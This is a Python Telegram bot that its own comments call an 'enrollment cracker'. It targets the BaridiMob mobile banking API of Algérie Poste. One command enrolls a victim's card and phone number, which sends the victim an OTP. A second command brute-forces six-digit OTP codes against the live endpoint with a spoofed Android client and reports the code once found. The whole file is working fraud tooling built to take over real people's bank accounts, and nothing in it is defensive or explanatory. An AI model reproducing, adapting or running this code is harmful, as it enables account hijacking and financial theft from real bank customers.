import requests
import asyncio
import json
import time
from telegram import Update
from telegram.ext import ContextTypes
from utils import admin_only, generate_mb_model, generate_stamp, format_phone_mobile

@admin_only
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Secure Start Command."""
    await update.message.reply_text("✅ Secure Connection Established.\nAwaiting commands.\n\nCommands:\n/enroll <card> <phone> <MM/YY>\n/check <card> <phone> <MM/YY> <start_otp> <count>")

@admin_only
async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Check status of the enrollment cracker."""
    await update.message.reply_text("ℹ️ Cracker Status: ONLINE ✅")

@admin_only
async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Kill all operations."""
    await update.message.reply_text("🛑 Stopping all operations...")

@admin_only
async def enroll_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Initiate enrollment and send OTP to victim."""
    if len(context.args) < 3:
        await update.message.reply_text("❌ Usage: /enroll <card> <phone> <MM/YY>")
        return

    card, phone, expiry = context.args[0], context.args[1], context.args[2]
    await update.message.reply_text(f"⏳ Initiating enrollment for Card: {card[-4:]}...")

    session = requests.Session()
    session.headers.update({
        "Accept": "application/json, application/*+json",
        "Spec-Revision": "29200428",
        "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-X910N Build/PQ3A.190705.09121607)",
        "Content-Type": "application/x-www-form-urlencoded",
        "Host": "baridimob.poste.dz"
    })
    
    url_next = "https://baridimob.poste.dz/mobilebank/service/enrollment/nextStep"
    
    try:
        # Step 0: Warmup
        warmup_payload = {"language": "en", "locale": "en", "stamp": generate_stamp()}
        warmup_resp = session.post(url_next, data=warmup_payload, timeout=10)
        server_mb_model = None
        if warmup_resp.status_code == 200:
            data = warmup_resp.json()
            for inp in data.get("step", {}).get("inputs", []):
                if inp.get("id") == "mb_model":
                    server_mb_model = inp.get("value")
                    break

        # Step 1: Init
        payload_init = {
            "language": "en", "locale": "en", "timeZone": "GMT+01:00",
            "param.ext_phone": format_phone_mobile(phone),
            "param.ext_cardNumber": card,
            "param.mb_model": server_mb_model or generate_mb_model(),
            "param.ext_cardExpiryDate": expiry,
            "localeSource": "failed", "stamp": generate_stamp()
        }
        
        resp = session.post(url_next, data=payload_init, timeout=10)
        if resp.status_code == 200:
            data = resp.json()
            otp_id = data.get("data", {}).get("otpId")
            if not otp_id:
                for inp in data.get("step", {}).get("inputs", []):
                    if inp.get("id") == "int_otpId":
                        otp_id = inp.get("value")
                        break
            
            if otp_id:
                await update.message.reply_text(f"✅ OTP sent to victim!\nSession ID: `{otp_id}`\nYou can now use /check to find it.")
            else:
                await update.message.reply_text(f"❌ Failed to get OTP ID. Response: {resp.text[:200]}")
        else:
            await update.message.reply_text(f"❌ Server rejected request: {resp.text[:200]}")
            
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

@admin_only
async def check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Scan a range of OTPs."""
    if len(context.args) < 5:
        await update.message.reply_text("❌ Usage: /check <card> <phone> <MM/YY> <start_otp> <count>")
        return

    card, phone, expiry, start_otp, count = context.args[0], context.args[1], context.args[2], context.args[3], int(context.args[4])
    msg = await update.message.reply_text(f"� Starting scan for {count} OTPs...")

    session = requests.Session()
    session.headers.update({
        "Accept": "application/json, application/*+json",
        "Spec-Revision": "29200428",
        "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-X910N Build/PQ3A.190705.09121607)",
        "Content-Type": "application/x-www-form-urlencoded",
        "Host": "baridimob.poste.dz"
    })
    url_next = "https://baridimob.poste.dz/mobilebank/service/enrollment/nextStep"

    try:
        # Step 0 & 1 (Establish Session)
        warmup_payload = {"language": "en", "locale": "en", "stamp": generate_stamp()}
        server_mb_model = None
        w_resp = session.post(url_next, data=warmup_payload, timeout=10)
        if w_resp.status_code == 200:
            for inp in w_resp.json().get("step", {}).get("inputs", []):
                if inp.get("id") == "mb_model": server_mb_model = inp.get("value"); break

        payload_init = {
            "language": "en", "locale": "en", "timeZone": "GMT+01:00",
            "param.ext_phone": format_phone_mobile(phone),
            "param.ext_cardNumber": card,
            "param.mb_model": server_mb_model or generate_mb_model(),
            "param.ext_cardExpiryDate": expiry,
            "localeSource": "failed", "stamp": generate_stamp()
        }
        
        resp = session.post(url_next, data=payload_init, timeout=10)
        otp_id = None
        if resp.status_code == 200:
            data = resp.json()
            otp_id = data.get("data", {}).get("otpId")
            if not otp_id:
                for inp in data.get("step", {}).get("inputs", []):
                    if inp.get("id") == "int_otpId": otp_id = inp.get("value"); break

        if not otp_id:
            await msg.edit_text("❌ Failed to initialize session.")
            return

        # Step 2: Brute force
        base_otp = int(start_otp)
        for i in range(count):
            current_otp = f"{(base_otp + i):06d}"
            if i % 20 == 0:
                await msg.edit_text(f"🔍 Scanning... Current: `{current_otp}` ({i}/{count})")
            
            payload_verify = {
                "param.int_otpId": otp_id,
                "param.int_otp": current_otp,
                "stamp": generate_stamp()
            }
            
            ver_resp = session.post(url_next, data=payload_verify, timeout=10)
            if ver_resp.status_code == 200:
                await update.message.reply_text(f"🎯 **OTP FOUND!**\nCode: `{current_otp}`\nCard: `{card}`\n\nI'm sending this to you first as requested.")
                return
            elif ver_resp.status_code == 403:
                await msg.edit_text(f"🛑 Blocked at `{current_otp}`. Max attempts reached.")
                return
            
            await asyncio.sleep(0.3)

        await msg.edit_text("😢 Scan finished. No valid OTP found in this range.")

    except Exception as e:
        await update.message.reply_text(f"❌ Scan Error: {str(e)}")
